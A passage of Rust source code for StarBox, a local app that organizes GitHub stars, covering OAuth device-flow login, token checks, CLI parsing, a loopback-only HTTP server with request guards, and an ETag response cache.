    // must succeed before an existing catalog can be replaced.
    if let Some(Some(prev)) = prev_state.as_ref() {
        if let Err(e) = snapshot_daily_if_needed(dir, prev, now_ms) {
            eprintln!("Warning: could not save daily restore point: {e}");
        }
    }
    if let Some(obj) = parsed.as_object_mut() {
        obj.insert("updated_at".into(), json!(new_updated));
    }
    commit_state_in(dir, &parsed.to_string(), existing.as_deref(), new_updated)?;
    Ok(json!({"ok": true, "path": state_file.display().to_string(), "updated_at": new_updated}))
}

/// GitHub OAuth device flow (optional). Register a free OAuth app at
/// github.com/settings/developers, enable "Device flow", then run with
/// STARBOX_GITHUB_CLIENT_ID=<client id>. No client secret needed; the
/// resulting token is handed to the browser and never stored server-side.
fn oauth_client_id() -> Option<String> {
    std::env::var("STARBOX_GITHUB_CLIENT_ID").ok()
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
}

fn github_post_form(url: &str, form: &[(&str, &str)]) -> Result<Value, (u16, String)> {
    let body: String = form.iter()
        .map(|(k, v)| format!("{k}={}", url_encode(v)))
        .collect::<Vec<_>>().join("&");
    let mut resp = agent().post(url)
        .header("User-Agent", concat!("StarBox/", env!("CARGO_PKG_VERSION")))
        .header("Accept", "application/json")
        .header("Content-Type", "application/x-www-form-urlencoded")
        .send(body.as_str())
        .map_err(|e| (502, format!("Could not reach github.com: {e}")))?;
    let code = resp.status().as_u16();
    let data = read_json_capped(&mut resp, 64 * 1024)
        .map_err(|e| (502, format!("GitHub sent something unreadable (HTTP {code}): {e}")))?;
    if code >= 500 {
        return Err((502, format!("GitHub OAuth is having trouble (HTTP {code}). Try again in a moment.")));
    }
    Ok(data)
}

fn url_encode(s: &str) -> String {
    s.bytes().map(|b| match b {
        b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => (b as char).to_string(),
        _ => format!("%{b:02X}"),
    }).collect()
}

fn oauth_start() -> Result<Value, (u16, String)> {
    let client_id = oauth_client_id().ok_or((501,
        "OAuth is not configured. Register a free OAuth app at github.com/settings/developers (enable Device flow), then restart StarBox with STARBOX_GITHUB_CLIENT_ID=<your client id>.".to_string()))?;
    let data = github_post_form("https://github.com/login/device/code",
        &[("client_id", &client_id), ("scope", "user public_repo")])?;
    if let Some(err) = data.get("error").and_then(|v| v.as_str()) {
        return Err((502, format!("GitHub OAuth error: {err}. Check the client id and that Device flow is enabled on the app.")));
    }
    let user_code = data.get("user_code").and_then(|v| v.as_str()).unwrap_or("");
    let device_code = data.get("device_code").and_then(|v| v.as_str()).unwrap_or("");
    if user_code.is_empty() || device_code.is_empty() {
        return Err((502, "GitHub didn't return a device code. Check the client id and that Device flow is enabled.".into()));
    }
    let verification_uri = data.get("verification_uri").and_then(|v| v.as_str())
        .filter(|u| u.starts_with("https://github.com/"))
        .unwrap_or("https://github.com/login/device");
    Ok(json!({
        "user_code": user_code,
        "verification_uri": verification_uri,
        "device_code": device_code,
        "expires_in": data.get("expires_in").and_then(|v| v.as_u64()).unwrap_or(900),
        "interval": data.get("interval").and_then(|v| v.as_u64()).unwrap_or(5),
    }))
}

fn oauth_poll(body: &str) -> Result<Value, (u16, String)> {
    let client_id = oauth_client_id()
        .ok_or((501, "OAuth is not configured.".to_string()))?;
    let parsed: Value = serde_json::from_str(body)
        .map_err(|_| (400, "Send JSON like {\"device_code\": \"…\"}".to_string()))?;
    let device_code = parsed.get("device_code").and_then(|v| v.as_str()).unwrap_or("");
    if device_code.is_empty() || device_code.len() > 200 {
        return Err((400, "Missing device_code.".into()));
    }
    let data = github_post_form("https://github.com/login/oauth/access_token", &[
        ("client_id", &client_id),
        ("device_code", device_code),
        ("grant_type", "urn:ietf:params:oauth:grant-type:device_code"),
    ])?;
    if let Some(token) = data.get("access_token").and_then(|v| v.as_str()) {
        return Ok(json!({"status": "ok", "token": token}));
    }
    match data.get("error").and_then(|v| v.as_str()).unwrap_or("") {
        "authorization_pending" => Ok(json!({"status": "pending"})),
        "slow_down" => Ok(json!({"status": "slow_down",
            "interval": data.get("interval").and_then(|v| v.as_u64()).unwrap_or(10)})),
        "expired_token" => Ok(json!({"status": "expired"})),
        "access_denied" => Ok(json!({"status": "denied"})),
        "" => Err((502, "GitHub OAuth returned neither a token nor an error. Try Connect again.".into())),
        other => Err((502, format!("GitHub OAuth error: {other}"))),
    }
}

/// Split GitHub's X-OAuth-Scopes header into scope names. Fine-grained
/// tokens send no such header, so this is empty for them.
fn parse_scopes(header: Option<&str>) -> Vec<String> {
    header.unwrap_or("").split(',').map(str::trim)
        .filter(|s| !s.is_empty()).map(String::from).collect()
}

/// What a classic token can do beyond reading: `user` unlocks GitHub Lists
/// sync; `public_repo` (or `repo`) unlocks unstar.
fn token_caps(scopes: &[String]) -> (bool, bool) {
    let has = |want: &str| scopes.iter().any(|s| s == want);
    (has("user"), has("public_repo") || has("repo"))
}

/// GET /api/token-check — confirm a pasted token works and say which
/// write-back features it enables. The token is sent only to
/// api.github.com and is never stored or logged.
fn token_check(token: Option<&str>) -> Result<Value, (u16, String)> {
    let token = token.ok_or((400, "Paste a token first.".to_string()))?;
    let agent = agent();
    let mut resp = agent.get("https://api.github.com/user")
        .header("User-Agent", concat!("StarBox/", env!("CARGO_PKG_VERSION")))
        .header("X-GitHub-Api-Version", "2022-11-28")
        .header("Authorization", &format!("Bearer {}", token.trim()))
        .header("Accept", "application/vnd.github+json")
        .call()
        .map_err(|e| (502, format!("Could not reach api.github.com: {e}")))?;
    let code = resp.status().as_u16();
    if code == 401 {
        return Err((401, "GitHub did not accept this token. It may be expired or copied wrong. Copy it again, or make a new token.".into()));
    }
    if !(200..300).contains(&code) {
        return Err((code, github_error_message(&mut resp, code)));
    }
    let scopes = parse_scopes(resp.headers().get("x-oauth-scopes").and_then(|v| v.to_str().ok()));
    let (can_lists, can_unstar) = token_caps(&scopes);
    let body = read_json_capped(&mut resp, 64 * 1024)
        .map_err(|e| (502, format!("GitHub sent something unreadable: {e}")))?;
    let login = body.get("login").and_then(|v| v.as_str()).unwrap_or("");
    Ok(json!({"ok": true, "login": login, "can_lists": can_lists, "can_unstar": can_unstar}))
}

const USAGE: &str = "StarBox — your GitHub stars, organized.\n\nUSAGE:\n  starbox [--port 7878]        serve the UI (open the launch link it prints)\n  starbox search <query>       search your catalog (operators supported)\n  starbox list [--category X] [--status want] [--limit N]\n  starbox show <owner/repo>    project details + your notes\n  starbox categories|stats|changes\n  starbox backups              list restore points\n  starbox restore <name|latest>  restore a saved copy\n  starbox mcp                  MCP server over stdio for coding agents\n\nENV:\n  PORT           port to listen on (default 7878)\n  STARBOX_DATA_DIR  where state.json lives (default ~/.starbox)\n  STARBOX_GITHUB_CLIENT_ID  OAuth app client id for Connect GitHub\n  GITHUB_TOKEN   optional token for higher GitHub API rate limits\n                 (or paste one in the UI — it stays in your browser)";

#[derive(Debug, PartialEq)]
enum Command {
    Search { query: String },
    List { category: Option<String>, status: Option<String>, limit: usize },
    Show { name: String },
    Categories,
    Stats,
    Changes,
    Backups,
    Restore { name: String },
    Mcp,
}

#[derive(Debug, PartialEq)]
enum MainAction {
    Serve { port: u16 },
    Run(Command),
    Version,
    Help,
}

fn parse_port(value: &str, source: &str) -> Result<u16, String> {
    match value.trim().parse::<u16>() {
        Ok(0) | Err(_) => Err(format!("invalid {source} value: {value:?} (expected 1-65535)")),
        Ok(v) => Ok(v),
    }
}

/// Value for a `--flag value` / `--flag=value` pair at args[i].
/// Returns (value, next_index).
fn flag_value(args: &[String], i: usize, flag: &str) -> Result<(String, usize), String> {
    if let Some(v) = args[i].strip_prefix(&format!("{flag}=")) {
        if v.is_empty() {
            return Err(format!("missing value for {flag}"));
        }
        return Ok((v.to_string(), i + 1));
    }
    match args.get(i + 1) {
        Some(v) if !v.starts_with("--") => Ok((v.clone(), i + 2)),
        _ => Err(format!("missing value for {flag}")),
    }
}

fn parse_command(args: &[String]) -> Result<Command, String> {
    let Some(cmd) = args.first().map(|s| s.as_str()) else {
        return Err("missing command".into());
    };
    let rest = &args[1..];
    match cmd {
        "search" => {
            if let Some(bad) = rest.iter().find(|a| a.starts_with("--")) {
                return Err(format!("unknown flag for search: {bad}"));
            }
            let query = rest.join(" ");
            if query.trim().is_empty() {
                return Err("search needs a query".into());
            }
            Ok(Command::Search { query })
        }
        "list" => {
            let (mut category, mut status, mut limit) = (None, None, 50usize);
            let mut i = 0;
            while i < rest.len() {
                let arg = rest[i].as_str();
                let flag = arg.split('=').next().unwrap_or(arg);
                match flag {
                    "--category" => { let (v, n) = flag_value(rest, i, flag)?; category = Some(v); i = n; }
                    "--status" => { let (v, n) = flag_value(rest, i, flag)?; status = Some(v); i = n; }
                    "--limit" => {
                        let (v, n) = flag_value(rest, i, flag)?;
                        limit = v.parse::<usize>().ok().filter(|&n| n > 0)
                            .ok_or_else(|| format!("invalid --limit value: {v:?} (expected a positive number)"))?;
                        i = n;
                    }
                    _ if arg.starts_with('-') => return Err(format!("unknown flag for list: {arg}")),
                    _ => return Err(format!("unexpected argument for list: {arg}")),
                }
            }
            Ok(Command::List { category, status, limit })
        }
        "show" => match rest {
            [name] if !name.starts_with('-') => Ok(Command::Show { name: name.clone() }),
            [] => Err("show needs an owner/repo".into()),
            _ => Err("show takes exactly one owner/repo".into()),
        },
        "backups" => {
            if let Some(extra) = rest.first() {
                return Err(format!("backups takes no arguments (got {extra})"));
            }
            Ok(Command::Backups)
        }
        "restore" => match rest {
            [name] if !name.starts_with('-') => Ok(Command::Restore { name: name.clone() }),
            [] => Err("restore needs a restore point name or latest".into()),
            _ => Err("restore takes exactly one restore point name or latest".into()),
        },
        "categories" | "stats" | "changes" | "mcp" => {
            if let Some(extra) = rest.first() {
                return Err(format!("{cmd} takes no arguments (got {extra})"));
            }
            Ok(match cmd {
                "categories" => Command::Categories,
                "stats" => Command::Stats,
                "changes" => Command::Changes,
                _ => Command::Mcp,
            })
        }
        other => Err(format!("unknown command: {other}")),
    }
}

/// Strict argument parsing: a typo must never silently start the server or
/// list the whole catalog. Errors exit 2 with usage (see main).
fn parse_main_args(args: &[String], env_port: Option<&str>) -> Result<MainAction, String> {
    let env_serve_port = || match env_port {
        Some(v) if !v.trim().is_empty() => parse_port(v, "PORT"),
        _ => Ok(7878),
    };
    let Some(first) = args.first() else {
        return Ok(MainAction::Serve { port: env_serve_port()? });
    };
    if ["search", "list", "show", "stats", "categories", "changes", "backups", "restore", "mcp"]
        .contains(&first.as_str())
    {
        return parse_command(args).map(MainAction::Run);
    }
    let mut port: Option<u16> = None;
    let mut i = 0;
    while i < args.len() {
        let arg = args[i].as_str();
        let flag = arg.split('=').next().unwrap_or(arg);
        match flag {
            "--port" | "-p" => {
                let (v, n) = flag_value(args, i, flag)?;
                port = Some(parse_port(&v, "--port")?);
                i = n;
            }
            "--version" | "-V" if arg == flag => return Ok(MainAction::Version),
            "--help" | "-h" if arg == flag => return Ok(MainAction::Help),
            _ if arg.starts_with('-') => return Err(format!("unknown flag: {arg}")),
            _ => return Err(format!("unknown command: {arg}")),
        }
    }
    // Ambient PORT applies only when serving and no explicit --port was given;
    // it must never break CLI, MCP, --version, or --help.
    let port = match port {
        Some(p) => p,
        None => env_serve_port()?,
    };
    Ok(MainAction::Serve { port })
}

fn main() {
    #[cfg(unix)]
    unsafe { libc_signal_pipe(); }
    let args: Vec<String> = std::env::args().skip(1).collect();
    let env_port = std::env::var("PORT").ok();
    match parse_main_args(&args, env_port.as_deref()) {
        Ok(MainAction::Serve { port }) => {
            if let Err(e) = serve(port) {
                eprintln!("Could not listen on 127.0.0.1:{port}: {e}");
                eprintln!("Is another StarBox already running? Try: starbox --port 7879");
                std::process::exit(1);
            }
        }
        // CLI / MCP subcommands read ~/.starbox/state.json directly.
        Ok(MainAction::Run(cmd)) => std::process::exit(cli(&cmd)),
        Ok(MainAction::Version) => println!("starbox {}", env!("CARGO_PKG_VERSION")),
        Ok(MainAction::Help) => println!("{USAGE}"),
        Err(e) => {
            eprintln!("error: {e}\n\n{USAGE}");
            std::process::exit(2);
        }
    }
}

#[cfg(unix)]
fn fill_random(buf: &mut [u8]) -> std::io::Result<()> {
    let mut f = std::fs::File::open("/dev/urandom")?;
    f.read_exact(buf)
}

#[cfg(windows)]
#[link(name = "bcrypt")]
extern "system" {
    #[link_name = "BCryptGenRandom"]
    fn bcrypt_gen_random(
        h_algorithm: *mut std::ffi::c_void,
        pb_buffer: *mut u8,
        cb_buffer: u32,
        dw_flags: u32,
    ) -> i32;
}

#[cfg(windows)]
fn fill_random(buf: &mut [u8]) -> std::io::Result<()> {
    const BCRYPT_USE_SYSTEM_PREFERRED_RNG: u32 = 0x0000_0002;
    let len = u32::try_from(buf.len()).map_err(|_| {
        std::io::Error::new(std::io::ErrorKind::InvalidInput, "random buffer too large")
    })?;
    let status = unsafe {
        bcrypt_gen_random(
            std::ptr::null_mut(),
            buf.as_mut_ptr(),
            len,
            BCRYPT_USE_SYSTEM_PREFERRED_RNG,
        )
    };
    if status == 0 {
        Ok(())
    } else {
        Err(std::io::Error::new(
            std::io::ErrorKind::Other,
            format!("BCryptGenRandom failed ({status})"),
        ))
    }
}

#[cfg(not(any(unix, windows)))]
fn fill_random(_buf: &mut [u8]) -> std::io::Result<()> {
    Err(std::io::Error::new(
        std::io::ErrorKind::Unsupported,
        "no secure random source on this platform",
    ))
}

fn new_api_token() -> std::io::Result<String> {
    let mut bytes = [0u8; 32];
    fill_random(&mut bytes)?;
    let mut token = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        use std::fmt::Write as _;
        let _ = write!(&mut token, "{b:02x}");
    }
    Ok(token)
}

fn api_token_matches(provided: Option<&str>, expected: &str) -> bool {
    let Some(provided) = provided else { return false; };
    let a = provided.as_bytes();
    let b = expected.as_bytes();
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for (x, y) in a.iter().zip(b.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

/// Run the StarBox server on 127.0.0.1:`port` forever (`port` 0 lets the OS
/// choose a free port). Reports the actual bound port and a fresh per-launch
/// API token once the listener is bound, before accepting requests.
pub fn serve_with_ready<F: FnOnce(u16, &str)>(port: u16, ready: F) -> std::io::Result<()> {
    let addr = format!("127.0.0.1:{port}");
    let server = Arc::new(Server::http(&addr).map_err(|e| {
        // tiny_http boxes the io error; recover its kind so AddrInUse is
        // only claimed when the port really is taken.
        let msg = e.to_string();
        let kind = if msg.contains("Address already in use") {
            std::io::ErrorKind::AddrInUse
        } else if msg.contains("Permission denied") {
            std::io::ErrorKind::PermissionDenied
        } else {
            std::io::ErrorKind::Other
        };
        std::io::Error::new(kind, format!("could not listen on {addr}: {msg}"))
    })?);
    let actual_port = server.server_addr().to_ip().map(|a| a.port()).ok_or_else(|| {
        std::io::Error::new(std::io::ErrorKind::Other, "could not determine listening port")
    })?;
    let api_token: Arc<str> = Arc::from(new_api_token()?);
    let cache: Cache = Arc::new(Mutex::new(HashMap::new()));
    ready(actual_port, &api_token);

    for request in server.incoming_requests() {
        if ACTIVE_HANDLERS.fetch_add(1, Ordering::SeqCst) >= MAX_HANDLERS {
            ACTIVE_HANDLERS.fetch_sub(1, Ordering::SeqCst);
            let _ = request.respond(
                json_response(json!({"error": "StarBox is busy — try again in a moment."}))
                    .with_status_code(StatusCode(503)),
            );
            continue;
        }
        let cache = Arc::clone(&cache);
        let api_token = Arc::clone(&api_token);
        let spawned = std::thread::Builder::new().spawn(move || {
            struct Slot;
            impl Drop for Slot {
                fn drop(&mut self) { ACTIVE_HANDLERS.fetch_sub(1, Ordering::SeqCst); }
            }
            let _slot = Slot; // released even if handle() panics
            handle(request, cache, actual_port, api_token);
        });
        if spawned.is_err() {
            // Thread creation failed (resource exhaustion): free the slot
            // and keep accepting rather than panicking the whole server.
            ACTIVE_HANDLERS.fetch_sub(1, Ordering::SeqCst);
        }
    }
    #[allow(unreachable_code)]
    Ok(())
}

/// Run the StarBox server on 127.0.0.1:`port` forever and print the launch
/// link for the CLI/browser UI. The desktop shell uses `serve_with_ready`.
pub fn serve(port: u16) -> std::io::Result<()> {
    serve_with_ready(port, |actual_port, token| {
        println!("⭐ StarBox is running at http://127.0.0.1:{actual_port}");
        println!("   Open this launch link: http://127.0.0.1:{actual_port}/?starbox_token={token}");
        println!("   State (catalog, notes, tags) persists in {}", state_path().display());
        println!("   Enter a GitHub username, or paste a list of repos. Ctrl+C to stop.");
    })
}

/// GITHUB_TOKEN env fallback (reads only). A malformed value used to be
/// silently discarded — warn once on stderr so rate limits aren't a mystery.
fn env_token() -> Option<String> {
    static WARNED: OnceLock<()> = OnceLock::new();
    let raw = std::env::var("GITHUB_TOKEN").ok()?;
    let t = raw.trim().strip_prefix("Bearer ").unwrap_or(raw.trim()).trim().to_string();
    if t.is_empty() {
        return None;
    }
    if t.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.')) {
        Some(t)
    } else {
        WARNED.get_or_init(|| eprintln!(
            "Warning: GITHUB_TOKEN is set but doesn't look like a GitHub token; ignoring it."));
        None
    }
}

/// Loopback host with the exact port this server is bound to. A bare host is
/// accepted only on port 80, where browsers omit the default port.
fn host_allowed(value: &str, port: u16) -> bool {
    let h = value.trim().to_ascii_lowercase();
    let port_text = port.to_string();
    for name in ["127.0.0.1", "localhost", "[::1]"] {
        if h == name {
            return port == 80;
        }
        if let Some(rest) = h.strip_prefix(name).and_then(|r| r.strip_prefix(':')) {
            if rest == port_text {
                return true;
            }
        }
    }
    false
}

fn origin_allowed(value: Option<&str>, port: u16) -> bool {
    let Some(raw) = value else { return true; };
    let o = raw.trim().to_ascii_lowercase();
    let Some(rest) = o.strip_prefix("http://") else { return false; };
    host_allowed(rest, port)
}

fn handle(mut req: tiny_http::Request, cache: Cache, port: u16, api_token: Arc<str>) {
    let url = req.url().to_string();
    let (path, query) = match url.split_once('?') {
        Some((p, q)) => (p.to_string(), q.to_string()),
        None => (url.clone(), String::new()),
    };
    // Local-only guard: reject DNS-rebinding / cross-site requests. Any site
    // can POST to 127.0.0.1; a foreign Host/Origin or the wrong port means it
    // isn't our UI.
    let host_ok = header_value(&req, "host")
        .map(|h| host_allowed(&h, port))
        .unwrap_or(false);
    let origin_ok = origin_allowed(header_value(&req, "origin").as_deref(), port);
    if !host_ok || !origin_ok {
        let _ = req.respond(
            json_response(json!({"error": "Forbidden: StarBox only answers its own local UI."}))
                .with_status_code(StatusCode(403)),
        );
        return;
    }
    // Every API route needs the per-launch token. Check it before reading a
    // request body, parsing GitHub credentials, or starting any upstream work.
    if path.starts_with("/api/") {
        let supplied = header_value(&req, "x-starbox-token");
        let expected: &str = &api_token;
        if !api_token_matches(supplied.as_deref(), expected) {
            let response = json_response(json!({
                "error": "This tab is not connected to StarBox. Open the launch link printed by StarBox."
            }))
            .with_status_code(StatusCode(401))
            // Lets the UI tell a missing StarBox token apart from GitHub 401s.
            .with_header(Header::from_bytes(&b"X-StarBox-Auth"[..], &b"required"[..]).unwrap());
            let _ = req.respond(response);
            return;
        }
    }
    // Write endpoints never inherit the env token: a local process that can
    // reach this port must not gain star-write power it doesn't hold.
    let is_write = matches!(path.as_str(), "/api/unstar" | "/api/restar" | "/api/lists-sync");
    let token = match parse_token_header(header_value(&req, "x-github-token").as_deref()) {
        Ok(Some(t)) => Some(t),
        Ok(None) if !is_write => env_token(),
        Ok(None) => None,
        Err((code, msg)) => {
            let _ = req.respond(
                json_response(json!({"error": msg})).with_status_code(StatusCode(code)),
            );
            return;
        }
    };

    let result: Result<Response<std::io::Cursor<Vec<u8>>>, (u16, String)> = {
    let deadline = Instant::now() + REQUEST_BUDGET;
    match (req.method(), path.as_str()) {
        (Method::Get, "/") | (Method::Get, "/index.html") | (Method::Head, "/") => Ok(html_response(INDEX_HTML)),
        (Method::Get, "/logo.svg") | (Method::Head, "/logo.svg") => Ok(svg_response(LOGO_SVG)),
        (Method::Get, "/api/health") => Ok(json_response(json!({"ok": true, "app": "starbox"}))),
        (Method::Get, "/api/state") => Ok(json_response(read_state())),
        (Method::Get, "/api/state/version") => Ok(json_response(read_state_version())),
        (Method::Get, "/api/backups") => Ok(json_response(list_backups())),
        (Method::Get, "/api/update") => Ok(json_response(update_check(token.as_deref(), deadline))),
        (Method::Post, "/api/backups/restore") => {
            read_json_body(&mut req, 16_000, "That restore request is too large.")
                .and_then(|body| restore_backup(&body)).map(json_response)
        }
        (Method::Get, "/api/oauth/status") => Ok(json_response(
            json!({"configured": oauth_client_id().is_some()}))),
        (Method::Get, "/api/token-check") => token_check(token.as_deref()).map(json_response),
        (Method::Post, "/api/oauth/start") => oauth_start().map(json_response),
        (Method::Post, "/api/oauth/poll") => {
            read_json_body(&mut req, 1_000_000, "That request is too large (1 MB max).")
                .and_then(|body| oauth_poll(&body)).map(json_response)
        }
        (Method::Post, "/api/state") => {
            read_json_body(&mut req, 16_000_000, "State is too large (16 MB max).")
                .and_then(|body| write_state(&body)).map(json_response)
        }
        (Method::Get, "/api/starred") => {
            let user = query_param(&query, "user").unwrap_or_default();
            let refresh = query_param(&query, "refresh").as_deref() == Some("1");
            starred(&user, token.as_deref(), &cache, refresh, deadline).map(json_response)
        }
        (Method::Get, "/api/detail") => {
            let repo = query_param(&query, "repo").unwrap_or_default();
            detail(&repo, token.as_deref(), &cache, deadline).map(json_response)
        }
        (Method::Get, "/api/theme-link") => {
            let link = query_param(&query, "url").unwrap_or_default();
            theme_from_link(&link).map(json_response)
        }
        (Method::Post, "/api/export") => {
            read_json_body(&mut req, 16_000_000, "That export is too large (16 MB max).")
                .and_then(|body| export_file(&body)).map(json_response)
        }
        (Method::Post, "/api/unstar") | (Method::Post, "/api/restar") | (Method::Post, "/api/lists-sync") => {
            read_json_body(&mut req, 1_000_000, "That request is too large (1 MB max).")
                .and_then(|body| match path.as_str() {
                    "/api/unstar" => unstar(&body, token.as_deref(), deadline),
                    "/api/restar" => restar(&body, token.as_deref(), deadline),
                    _ => lists_sync(&body, token.as_deref(), deadline),
                }).map(json_response)
        }
        (Method::Post, "/api/releases") => {
            read_json_body(&mut req, 1_000_000, "That request is too large (1 MB max).")
                .and_then(|body| releases(&body, token.as_deref(), deadline)).map(json_response)
        }
        (Method::Post, "/api/enrich") => {
            read_json_body(&mut req, 16_000_000, "That list is too large (16 MB max).")
                .and_then(|body| enrich(&body, token.as_deref(), &cache, deadline)).map(json_response)
        }
        (_, "/") | (_, "/index.html") | (_, "/api/health") | (_, "/api/starred")
        | (_, "/api/detail") | (_, "/api/enrich") | (_, "/api/releases") | (_, "/api/unstar") | (_, "/api/restar") | (_, "/api/lists-sync") | (_, "/api/export") | (_, "/api/state") | (_, "/api/state/version")
        | (_, "/api/oauth/status") | (_, "/api/oauth/start") | (_, "/api/oauth/poll") | (_, "/api/token-check") | (_, "/api/theme-link") | (_, "/api/backups") | (_, "/api/backups/restore") | (_, "/api/update") | (_, "/logo.svg") => {
            Err((405, "Method not allowed.".into()))
        }
        _ => Err((404, "Not found".into())),
    } };

    let response = match result {
        Ok(r) => r,
        Err((code, msg)) => json_response(json!({"error": msg})).with_status_code(StatusCode(code)),
    };
    let _ = req.respond(response);
}

// ---------- GitHub fetching ----------

/// One shared agent: connection pooling across calls. PlatformVerifier checks
/// certificates against the OS trust store, so StarBox also works behind
/// corporate/sandboxed proxies with their own CA. Proxy env vars are honored.
fn agent() -> ureq::Agent {
    static AGENT: OnceLock<ureq::Agent> = OnceLock::new();
    AGENT
        .get_or_init(|| {
            let mut builder = ureq::Agent::config_builder()
                .timeout_global(Some(CALL_TIMEOUT))
                .http_status_as_error(false)
                .tls_config(
                    ureq::tls::TlsConfig::builder()
                        .root_certs(ureq::tls::RootCerts::PlatformVerifier)
                        .build(),
                );
            let proxy_url = std::env::var("HTTPS_PROXY")
                .or_else(|_| std::env::var("https_proxy"))
                .or_else(|_| std::env::var("ALL_PROXY"))
                .or_else(|_| std::env::var("all_proxy"))
                .or_else(|_| std::env::var("HTTP_PROXY"))
                .or_else(|_| std::env::var("http_proxy"));
            if let Ok(proxy_url) = proxy_url {
                match ureq::Proxy::new(&proxy_url) {
                    Ok(proxy) => builder = builder.proxy(Some(proxy)),
                    // Never echo the URL or parse error: proxy URLs can
                    // embed credentials.
                    Err(_) => eprintln!("Warning: ignoring unparseable proxy URL from environment."),
                }
            }
            builder.build().into()
        })
        .clone()
}

/// Time left for one upstream call, capped at the normal per-call timeout.
fn remaining_timeout(deadline: Instant) -> Result<Duration, (u16, String)> {
    let now = Instant::now();
    let Some(rem) = deadline.checked_duration_since(now) else {
        return Err((504, DEADLINE_MSG.to_string()));
    };
    if rem.is_zero() {
        return Err((504, DEADLINE_MSG.to_string()));
    }
    Ok(rem.min(CALL_TIMEOUT))
}

/// True for statuses that mean every later GitHub call will fail the same way.
/// Batches stop on any 401/403/429, including generic forbidden answers.
fn fatal_github_status(code: u16, _msg: &str) -> bool {
    matches!(code, 401 | 403 | 429)
}

/// Same idea for GraphQL error messages that arrive inside an HTTP 200 body.
fn fatal_github_message(msg: &str) -> bool {
    let m = msg.to_ascii_lowercase();
    m.contains("bad credentials")
        || m.contains("rate limit")
        || m.contains("abuse detection")
        || m.contains("http 401")
        || m.contains("http 429")
}

/// ETag cache: GitHub 304 responses to authorized conditional requests don't
/// count against the rate limit, so repeat refreshes are near-free. Persisted
/// in ~/.starbox/cache.json (0600) so it survives restarts. Keyed by URL +
/// a hash of the token, so private data never crosses accounts.
struct EtagEntry { etag: String, body: Arc<Value>, size: usize, at: Instant, used: Instant, last_page: Option<u32> }

/// Read at most `max` bytes; an oversized cache file is ignored, not parsed.
fn read_limited_text(path: &std::path::Path, max: u64) -> Option<String> {
    let file = std::fs::File::open(path).ok()?;
    let mut text = String::new();
    file.take(max.saturating_add(1)).read_to_string(&mut text).ok()?;
    if text.len() as u64 > max { None } else { Some(text) }
}

fn load_etag_cache_from(text: &str) -> HashMap<String, EtagEntry> {
    let mut map = HashMap::new();
    let Ok(Value::Object(obj)) = serde_json::from_str::<Value>(text) else { return map; };
    let mut bytes = 0usize;
    let at = Instant::now().checked_sub(CACHE_TTL).unwrap_or_else(Instant::now);
    for (k, mut v) in obj {
        if map.len() >= MAX_ETAG_ENTRIES { break; }
        let Some(fields) = v.as_object_mut() else { continue; };
        let Some(etag) = fields.get("etag").and_then(|e| e.as_str()).map(String::from) else { continue; };
        let Some(body) = fields.remove("body") else { continue; };
        let size = json_size(&body);
        if size > MAX_ETAG_BYTES.saturating_sub(bytes) { continue; }
        bytes += size;
        let last_page = fields.get("last").and_then(|p| p.as_u64()).map(|p| p as u32);
        // Loaded entries revalidate on first use via ETag and are evicted
        // before entries fetched during this run.
        map.insert(k, EtagEntry { etag, body: Arc::new(body), size, at, used: at, last_page });
    }
    map
}

fn etag_cache() -> &'static Mutex<HashMap<String, EtagEntry>> {
    static CACHE: OnceLock<Mutex<HashMap<String, EtagEntry>>> = OnceLock::new();
    CACHE.get_or_init(|| {
        let path = data_dir().join("cache.json");
        let map = read_limited_text(&path, MAX_ETAG_FILE_BYTES)
            .map(|text| load_etag_cache_from(&text))
            .unwrap_or_default();
        Mutex::new(map)
    })
}
fn etag_key(url: &str, token: Option<&str>) -> String {
    use std::collections::hash_map::DefaultHasher;
    use std::hash::{Hash, Hasher};
    let mut h = DefaultHasher::new();
    token.unwrap_or("").hash(&mut h);
    format!("{url}#{:x}", h.finish())
}

/// Insert one entry, evicting least-recently-used ones to stay within bounds.
fn etag_put_limited(map: &mut HashMap<String, EtagEntry>, key: String, etag: String,
    body: Value, last_page: Option<u32>, max_entries: usize, max_bytes: usize) {
    let size = json_size(&body);
    if size > max_bytes || max_entries == 0 { return; }
    map.remove(&key);
    let mut total: usize = map.values().map(|e| e.size).sum();
    while !map.is_empty() && (map.len() >= max_entries || total.saturating_add(size) > max_bytes) {
        let oldest = map.iter().min_by_key(|(_, e)| e.used).map(|(k, _)| k.clone());
        let Some(k) = oldest else { break; };
        if let Some(removed) = map.remove(&k) { total = total.saturating_sub(removed.size); }
    }
    let now = Instant::now();
    map.insert(key, EtagEntry { etag, body: Arc::new(body), size, at: now, used: now, last_page });
}
fn etag_put(key: String, etag: String, body: Value, last_page: Option<u32>) {
    let mut map = etag_cache().lock().unwrap_or_else(|e| e.into_inner());
    etag_put_limited(&mut map, key, etag, body, last_page, MAX_ETAG_ENTRIES, MAX_ETAG_BYTES);
}

/// Serialize snapshot references without holding the cache lock or cloning bodies.
#[derive(Serialize)]
struct EtagFileEntry<'a> { etag: &'a str, body: &'a Value, last: Option<u32> }
struct EtagSnapshot { etag: String, body: Arc<Value>, last_page: Option<u32> }

fn save_etag_cache() {
    static LAST: OnceLock<Mutex<Instant>> = OnceLock::new();
    let last = LAST.get_or_init(|| Mutex::new(Instant::now().checked_sub(Duration::from_secs(60)).unwrap_or_else(Instant::now)));
    if let Ok(mut t) = last.lock() {
        if t.elapsed() < Duration::from_secs(5) { return; }
        *t = Instant::now();
    }
    // Snapshot under the lock, serialize and write outside it — disk IO and
    // JSON encoding must not block every other handler waiting on the cache.
    let snapshot: Option<Vec<(String, EtagSnapshot)>> = etag_cache().lock().ok().map(|map| {
        map.iter().map(|(k, e)| (k.clone(), EtagSnapshot {
            etag: e.etag.clone(), body: Arc::clone(&e.body), last_page: e.last_page,
        })).collect()
    });
    let text = snapshot.and_then(|snap| {
        let mut file: HashMap<&str, EtagFileEntry> = HashMap::with_capacity(snap.len());
        for (k, s) in &snap {
            file.insert(k.as_str(), EtagFileEntry {
                etag: &s.etag, body: s.body.as_ref(), last: s.last_page,
            });
        }
        serde_json::to_string(&file).ok()
    });
    if let Some(text) = text {
        let dir = data_dir();
        if std::fs::create_dir_all(&dir).is_ok() {
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
